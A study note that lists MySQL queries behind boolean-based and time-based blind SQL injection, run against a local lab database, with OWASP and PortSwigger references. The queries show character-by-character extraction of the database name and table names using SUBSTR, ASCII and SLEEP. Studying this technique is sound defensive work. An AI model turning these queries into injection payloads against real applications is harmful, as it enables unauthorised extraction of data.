# SQL commands typically used in Blind SQL Injection

## Boolean Type

- Connect to MySQL and select database:

```bash
mysql -u root -proot
```

```sql
USE mysql;
```

- Show all databases

```sql
show databases;
```

```sql
USE sqli_db;
```

- Get current database name:

```sql
SELECT DATABASE();
```

- Get length of current database name:

```sql
SELECT LENGTH(DATABASE());
```

- Boolean checks on length of database name:

```sql
SELECT LENGTH(DATABASE()) = 6;
```

```sql
SELECT LENGTH(DATABASE()) = 7;
```

```sql
SELECT LENGTH(DATABASE()) = 8;
```

```sql
SELECT LENGTH(DATABASE()) > 8;
```

```sql
SELECT LENGTH(DATABASE()) < 8;
```

- Extract substring (characters) of database name one by one:

```sql
SELECT SUBSTR(DATABASE(), 1, 1);
```

```sql
SELECT SUBSTR(DATABASE(), 2, 1);
```

```sql
SELECT SUBSTR(DATABASE(), 3, 1);
```

```sql
SELECT SUBSTR(DATABASE(), 4, 1);
```

```sql
SELECT SUBSTR(DATABASE(), 5, 1);
```

```sql
SELECT SUBSTR(DATABASE(), 6, 1);
```

```sql
SELECT SUBSTR(DATABASE(), 7, 1);
```

```sql
SELECT SUBSTR(DATABASE(), 1, 7);
```

- Get ASCII values of specific characters:

```sql
SELECT ASCII(SUBSTR(DATABASE(), 1, 1));
```

```sql
SELECT ASCII(SUBSTR(DATABASE(), 2, 1));
```

- Boolean conditions on ASCII values:

```sql
SELECT ASCII(SUBSTR(DATABASE(), 1, 1)) = 115;
```

```sql
SELECT ASCII(SUBSTR(DATABASE(), 1, 1)) < 100;
```

```sql
SELECT ASCII(SUBSTR(DATABASE(), 1, 1)) > 80;
```


## Time based

- Select the database:

```sql
USE sqli_db;
```

- Induce a time delay to confirm injection is possible:

```sql
SELECT SLEEP(10);
```

- Get database version:

```sql
SELECT VERSION();
```

- Time-based check if version starts with "5":

```sql
SELECT IF((SELECT VERSION()) LIKE "5%", SLEEP(10), NULL);
```

- Time-based check if version starts with "8":

```sql
SELECT IF((SELECT VERSION()) LIKE "8%", SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT VERSION()) LIKE "8%", SLEEP(100), NULL);
```

- Time-based check if the database name is a specific length:

```sql
SELECT IF((SELECT LENGTH(DATABASE())) = 7, SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT LENGTH(DATABASE())) = 9, SLEEP(10), NULL);
```

- Character-by-character extraction of the database name:

```sql
SELECT IF(SUBSTR(DATABASE(), 1, 1) = 's', SLEEP(10), NULL);
```

```sql
SELECT IF(SUBSTR(DATABASE(), 2, 1) = 'q', SLEEP(10), NULL);
```

```sql
SELECT IF(SUBSTR(DATABASE(), 3, 1) = 'l', SLEEP(10), NULL);
```

```sql
SELECT IF(SUBSTR(DATABASE(), 4, 1) = 'i', SLEEP(10), NULL);
```

```sql
SELECT IF(SUBSTR(DATABASE(), 5, 1) = '_', SLEEP(10), NULL);
```

```sql
SELECT IF(SUBSTR(DATABASE(), 6, 1) = 'd', SLEEP(10), NULL);
```

```sql
SELECT IF(SUBSTR(DATABASE(), 7, 1) = 'b', SLEEP(10), NULL);
```

- Full blind equality check for the full database name:

```sql
SELECT IF((SELECT DATABASE()) = "sqli_db", SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT DATABASE()) = "armour_db", SLEEP(10), NULL);
```

- Extracting table names from the current database, one by one and character by character:

```sql
SELECT IF((SELECT SUBSTR(table_name, 1, 1) FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1) = 'u', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT SUBSTR(table_name, 2, 1) FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1) = 's', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT SUBSTR(table_name, 3, 1) FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1) = 'e', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT SUBSTR(table_name, 4, 1) FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1) = 'r', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT SUBSTR(table_name, 5, 1) FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1) = 's', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1) = 'users', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1) = 'user', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT SUBSTR(table_name, 1, 1) FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 1,1) = 'c', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 1,1) = 'course', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 2,1) = 'student', SLEEP(10), NULL);
```

```sql
SELECT IF((SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 3,1) = 'users', SLEEP(10), NULL);
```

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [PortSwigger Web Security Academy — Blind SQL injection](https://portswigger.net/web-security/sql-injection/blind)
- [OWASP — Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [MySQL Reference Manual — String functions](https://dev.mysql.com/doc/refman/8.4/en/string-functions.html)
- [MySQL Reference Manual — Information Schema](https://dev.mysql.com/doc/refman/8.4/en/information-schema.html)

---

## Related
- [[Blind-SQL-Injection]] — parent technique
- [[Boolean-based-Blind-SQL-Injection]] — uses these commands
- [[Time-based-Blind-SQL-Injection]] — uses these commands
- [[Database-Enumeration]] — manual MySQL enumeration commands
- [[Using-information_schema-for-SQL-Injection]] — schema discovery commands
